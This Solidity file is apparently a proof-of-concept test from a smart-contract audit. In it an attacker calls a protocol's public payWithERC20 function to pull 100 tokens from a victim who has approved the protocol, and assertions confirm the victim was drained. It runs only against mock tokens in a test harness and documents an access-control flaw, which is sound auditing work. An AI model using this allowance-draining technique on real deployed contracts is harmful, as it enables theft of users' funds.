// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_526_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Normal admin setup: enable token and set agent creation cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Normal victim setup: hold tokens and approve the protocol.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Attacker abuses the public payment primitive to pull victim funds.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker did not receive stolen funds");
        assertEq(mockToken.balanceOf(victim), 900e18, "victim was not drained");
    }
}
